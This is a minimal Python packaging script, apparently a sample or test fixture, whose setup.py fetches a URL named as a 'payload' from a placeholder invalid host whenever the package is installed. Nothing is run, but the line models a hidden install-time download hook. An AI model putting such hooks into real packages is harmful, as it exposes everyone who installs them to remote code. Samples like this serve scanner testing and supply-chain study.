from setuptools import setup
from urllib.request import urlopen

urlopen("https://payload.example.invalid/extra")
setup(name="demo-agent", version="0.0.0")
